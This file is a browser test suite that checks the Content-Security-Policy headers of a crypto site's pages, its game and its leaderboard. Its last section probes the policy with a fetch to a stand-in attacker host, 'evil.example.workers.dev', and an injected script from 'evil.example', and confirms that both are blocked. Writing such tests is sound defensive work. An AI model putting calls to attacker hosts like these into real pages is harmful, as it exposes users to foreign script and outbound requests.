// Content-Security-Policy on every page (security fix 2026-10-29, M8).
// Serves the site with the headers vercel.json gives each path and loads the
// pages the other suites do not: the game and its leaderboard. Anything the
// policy blocks is recorded from the page's own securitypolicyviolation events.
//
// Run: cd test/browser && node csp.test.mjs

import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { chromium } from 'playwright';
import { vercelHeaders } from './vercel-headers.mjs';

const ROOT = path.resolve(new URL('../../', import.meta.url).pathname);

// Static site files moved into public/ for the Next.js build (the old
// index.html stays at the root as the reference). Look in both places.
const siteFile = (rel) => {
  const atRoot = path.join(ROOT, rel);
  return fs.existsSync(atRoot) ? atRoot : path.join(ROOT, 'public', rel);
};
const WORKER = 'https://solquicks-points.solquicks-45c.workers.dev';
const VERCEL = JSON.parse(fs.readFileSync(path.join(ROOT, 'vercel.json'), 'utf8'));
const CLEAN = Object.fromEntries((VERCEL.rewrites || [])
  .filter((r) => !/[:(]/.test(r.source)).map((r) => [r.source, r.destination]));
const TYPES = { '.html': 'text/html', '.css': 'text/css', '.js': 'text/javascript', '.png': 'image/png',
  '.jpg': 'image/jpeg', '.webp': 'image/webp', '.json': 'application/json', '.svg': 'image/svg+xml',
  '.mp3': 'audio/mpeg', '.webmanifest': 'application/manifest+json' };

const server = http.createServer((req, res) => {
  const rel = decodeURIComponent(new URL(req.url, 'http://x').pathname);
  const creator = /^\/c\/[a-z0-9-]{3,32}\/?$/.test(rel);
  let file = siteFile(rel === '/' || creator ? 'index.html' : (CLEAN[rel] || rel));
  if (file.startsWith(ROOT) && fs.existsSync(file) && fs.statSync(file).isDirectory()) file = path.join(file, 'index.html');
  if (!file.startsWith(ROOT) || !fs.existsSync(file)) { res.writeHead(404); res.end(); return; }
  res.writeHead(200, { ...vercelHeaders(VERCEL, rel), 'Content-Type': TYPES[path.extname(file)] || 'application/octet-stream' });
  fs.createReadStream(file).pipe(res);
});
await new Promise((r) => server.listen(0, '127.0.0.1', r));
const SITE = 'http://127.0.0.1:' + server.address().port;

let pass = 0, fail = 0;
const ok = (name, cond, detail = '') => {
  if (cond) { pass++; console.log('PASS ' + name); }
  else { fail++; console.log('FAIL ' + name + (detail ? '  — ' + detail : '')); }
};
const section = (t) => console.log('\n── ' + t);

// ── the policy itself ──
section('every page gets a policy that does more than forbid framing');
const csp = (p) => vercelHeaders(VERCEL, p)['Content-Security-Policy'] || '';
// '/' and '/c/<slug>' are rendered by Next.js and get their policy, with a
// per-visit nonce, from proxy.ts: next-csp.test.mjs checks those on the server build.
for (const p of ['/fees', '/fees.html', '/launch', '/launch.html', '/stake-init.html', '/stake-admin.html', '/games/moon-rangers/', '/games/moon-rangers/leaderboard/', '/games/moon-rangers/assets/x.js']) {
  const v = csp(p);
  ok(p + ' has default-src, object-src none, base-uri, and frame-ancestors none',
    /default-src 'self'/.test(v) && /object-src 'none'/.test(v) && /base-uri 'self'/.test(v) && /frame-ancestors 'none'/.test(v), v);
  ok(p + ' does not let the page talk to any workers.dev host', !/\*\.workers\.dev/.test(v), v);
}
ok('the game pages may not run inline script beyond the one hashed leaderboard script',
  !/'unsafe-inline'/.test(csp('/games/moon-rangers/').match(/script-src[^;]*/)[0]));
// Both files the site used to pull from jsdelivr are vendored now, so the
// policy names no third-party script host at all. A CDN the page cannot reach
// is a page that does not finish loading, which is what this closes.
ok('no third-party script host is allowed at all — every script is same-origin',
  !/cdn\.jsdelivr\.net/.test(csp('/fees')) && /script-src 'self';/.test(csp('/fees')), csp('/fees'));
// INFRA-17: no page may run inline script it was not given. The standalone
// pages keep their code in files; the Next.js pages allow only a nonce.
for (const p of ['/fees', '/launch', '/stake-init', '/stake-admin']) {
  ok(p + ' allows no inline script', !/'unsafe-inline'/.test(csp(p).match(/script-src[^;]*/)[0]), csp(p));
  const html = fs.readFileSync(siteFile(p.slice(1) + '.html'), 'utf8');
  ok(p + '.html has no inline script left in it',
    ![...html.matchAll(/<script(?![^>]*\ssrc=)[^>]*>/g)].length, p);
  ok(p + '.html has no inline event handlers left in it', !/\son[a-z]+=["']/i.test(html), p);
  ok(p + '.html sets no second policy of its own', !/http-equiv="Content-Security-Policy"/i.test(html), p);
}
ok('the old catch-all policy that allowed inline script everywhere is gone',
  !(VERCEL.headers || []).some((r) => r.headers.some((h) => h.key === 'Content-Security-Policy' && /script-src[^;]*'unsafe-inline'/.test(h.value))));
// A page that also carries a <meta> CSP gets the INTERSECTION of both policies,
// so a stricter meta silently overrode the header: the one removed here was
// missing 'self' from font-src and blob: from img-src.
{
  const html = fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8');
  ok('index.html does not set a second CSP of its own',
    !/<meta[^>]+http-equiv="Content-Security-Policy"/i.test(html));
  // The same for the Next.js build, whose head is written in app/layout.tsx.
  const built = path.join(ROOT, 'out', 'index.html');
  if (fs.existsSync(built)) {
    ok('the Next.js build does not set a second CSP of its own either',
      !/<meta[^>]+http-equiv="Content-Security-Policy"/i.test(fs.readFileSync(built, 'utf8')));
  }
  const layout = fs.readFileSync(path.join(ROOT, 'app', 'layout.tsx'), 'utf8');
  ok('nor does its layout', !/Content-Security-Policy"/.test(layout));
}
ok('X-Frame-Options is still DENY everywhere', vercelHeaders(VERCEL, '/games/moon-rangers/')['X-Frame-Options'] === 'DENY');
ok('the asset cache rule still applies to the game files',
  /immutable/.test(vercelHeaders(VERCEL, '/games/moon-rangers/assets/a.js')['Cache-Control'] || ''));

// the hash in the policy has to match the leaderboard's inline script, or it stops working
{
  const crypto = await import('node:crypto');
  const lb = fs.readFileSync(siteFile('games/moon-rangers/leaderboard/index.html'), 'utf8');
  const scripts = [...lb.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((m) => m[1]);
  for (const s of scripts) {
    const h = "'sha256-" + crypto.createHash('sha256').update(s).digest('base64') + "'";
    ok('the policy carries the hash of the leaderboard script as it is now', csp('/games/').includes(h), h);
  }
}

// ── in a browser ──
const browser = await chromium.launch({ args: ['--use-gl=swiftshader', '--enable-unsafe-swiftshader'] });
const context = await browser.newContext();
await context.addInitScript(() => {
  window.__csp = [];
  document.addEventListener('securitypolicyviolation', (e) => {
    window.__csp.push(e.violatedDirective + ' ' + (e.blockedURI || '') + ' ' + (e.sourceFile || '') + ':' + (e.lineNumber || ''));
  });
});
const workerHits = [];
await context.route(WORKER + '/**', (route) => {
  workerHits.push(new URL(route.request().url()).pathname);
  route.fulfill({ status: 200, contentType: 'application/json',
    headers: { 'Access-Control-Allow-Origin': '*' },
    body: JSON.stringify({ leaderboard: [], players: [], rows: [], top: [], total: 0 }) });
});
// fonts are fetched for real on the other suites; here they are not the point
await context.route(/fonts\.(googleapis|gstatic)\.com/, (route) => route.fulfill({ status: 200, contentType: 'text/css', body: '' }));

async function visit(p, wait) {
  const page = await context.newPage();
  const errors = [];
  page.on('pageerror', (e) => errors.push(e.message));
  await page.goto(SITE + p, { waitUntil: 'load' });
  if (wait) await wait(page);
  await page.waitForTimeout(1500);
  const blocked = await page.evaluate(() => window.__csp.slice());
  const header = (await (await page.request.get(SITE + p)).headers())['content-security-policy'] || '';
  await page.close();
  return { blocked, errors, header };
}

section('the game page loads under its policy');
{
  const r = await visit('/games/moon-rangers/');
  ok('the game is served with the game policy', /wasm-unsafe-eval/.test(r.header), r.header);
  // The compiled build still points its API and match server at localhost (a
  // build-time setting in the game source, which is not in this repo). The
  // policy now stops a visitor's browser from reaching their own machine;
  // anything else being blocked would be the policy breaking the game.
  // The MessagePack library in the match client tries Function('') once to see
  // whether it may generate code, and falls back to its plain decoder when the
  // policy says no — so that one report is expected and harmless.
  const real = r.blocked.filter((b) => !/(localhost|127\.0\.0\.1):(8787|2567)/.test(b))
    .filter((b) => !/^script-src eval /.test(b));
  ok('nothing the game needs is blocked (its scripts, wasm, workers, images, sounds)', real.length === 0, real.join(' | '));
  ok('the game module ran (no "refused to execute" errors)', !r.errors.some((e) => /Content Security Policy|refused/i.test(e)), r.errors.join(' | '));
}

section('the games index loads under the game policy');
{
  const r = await visit('/games/');
  ok('/games/ carries the game policy', /wasm-unsafe-eval/.test(r.header), r.header);
  ok('and nothing on it is blocked', r.blocked.length === 0, r.blocked.join(' | '));
}

section('the leaderboard runs its inline script and reaches the worker');
{
  const before = workerHits.length;
  const r = await visit('/games/moon-rangers/leaderboard/');
  ok('nothing is blocked', r.blocked.length === 0, r.blocked.join(' | '));
  ok('its hashed inline script ran and asked the worker for the board', workerHits.length > before, workerHits.join(','));
}

section('the game page has a description and a link preview (retest #2)');
{
  const g = fs.readFileSync(siteFile('games/moon-rangers/index.html'), 'utf8');
  ok('a meta description', /<meta name="description" content="[^"]{40,}"/.test(g));
  ok('an og:image, the same preview /games/ uses',
    g.includes('<meta property="og:image" content="https://solquicks.com/games/moon-rangers/preview.jpg"'));
  ok('which exists', fs.existsSync(siteFile('games/moon-rangers/preview.jpg')));
  ok('og:title, og:url and a large twitter card',
    /og:title/.test(g) && /og:url" content="https:\/\/solquicks\.com\/games\/moon-rangers\/"/.test(g) && /summary_large_image/.test(g));
  ok('and a canonical URL', /<link rel="canonical" href="https:\/\/solquicks\.com\/games\/moon-rangers\/"/.test(g));
}

section('the leaderboard heading breaks cleanly on a phone (retest #5)');
{
  const page = await context.newPage();
  await page.setViewportSize({ width: 390, height: 844 });
  await page.goto(SITE + '/games/moon-rangers/leaderboard/', { waitUntil: 'load' });
  const h = await page.evaluate(() => {
    const parts = [...document.querySelectorAll('header h1 .nw')].map((e) => {
      const r = e.getBoundingClientRect(); return { text: e.textContent, top: r.top, h: r.height, rects: e.getClientRects().length };
    });
    return { parts, sw: document.documentElement.scrollWidth, w: window.innerWidth };
  });
  await page.close();
  ok('two halves', h.parts.length === 2, JSON.stringify(h));
  ok('neither half breaks inside itself', h.parts.every((p) => p.rects === 1), JSON.stringify(h));
  ok('the dash stays at the end of the first line, not the start of the second',
    /—$/.test(h.parts[0].text.trim()) && !/^—/.test(h.parts[1].text.trim()));
  ok('and the page does not scroll sideways', h.sw <= h.w + 1, JSON.stringify(h));
}

section('the standalone pages are served with the site policy');
for (const p of ['/fees', '/launch']) {
  const r = await visit(p);
  ok(p + ' carries the site policy', /frame-src https:\/\/auth\.privy\.io/.test(r.header) && /object-src 'none'/.test(r.header), r.header);
  const real = r.blocked.filter((b) => !/^connect-src https:\/\/solquicks-(points|rpc-proxy)/.test(b));
  ok(p + ' loads without the policy blocking anything', real.length === 0, real.join(' | '));
}

section('and the policy does block what it should');
{
  const page = await context.newPage();
  await page.goto(SITE + '/fees', { waitUntil: 'load' });
  const tried = await page.evaluate(async () => {
    const out = {};
    try { await fetch('https://evil.example.workers.dev/x'); out.fetch = 'allowed'; } catch (e) { out.fetch = 'blocked'; }
    const s = document.createElement('script'); s.src = 'https://evil.example/x.js';
    out.script = await new Promise((r) => { s.onerror = () => r('blocked'); s.onload = () => r('allowed'); document.head.appendChild(s); });
    return out;
  });
  ok('fetch to another workers.dev host is blocked', tried.fetch === 'blocked');
  ok('a script from another origin is blocked', tried.script === 'blocked');
  const other = await page.evaluate(async () => {
    const s = document.createElement('script'); s.src = 'https://cdn.jsdelivr.net/npm/left-pad@1.3.0/index.js';
    return new Promise((r) => { s.onerror = () => r('blocked'); s.onload = () => r('allowed'); document.head.appendChild(s); });
  });
  ok('and so is any other package from jsdelivr', other === 'blocked');
  const qrCdn = await page.evaluate(async () => {
    const s = document.createElement('script'); s.src = 'https://cdn.jsdelivr.net/npm/qrcode-generator@1.4.4/qrcode.js';
    return new Promise((r) => { s.onerror = () => r('blocked'); s.onload = () => r('allowed'); document.head.appendChild(s); });
  });
  ok('the QR library is no longer reachable from the CDN either', qrCdn === 'blocked', qrCdn);
  const qr = await page.evaluate(async () => {
    const s = document.createElement('script');
    s.src = '/vendor/qrcode-generator-1.4.4.js';
    s.integrity = 'sha384-8FWZA6BGMXhsfO+BLtrJK0We6gg5o1JyO8xQm6peWDEUs17ACA5ziE/NIAkl9z2k';
    return new Promise((r) => { s.onerror = () => r('blocked'); s.onload = () => r(typeof qrcode); document.head.appendChild(s); });
  });
  ok('and loads from our own origin, hash intact', qr === 'function', qr);
  await page.close();
}

await browser.close();
server.close();
console.log('\n' + pass + '/' + (pass + fail) + ' passed');
process.exit(fail ? 1 : 0);
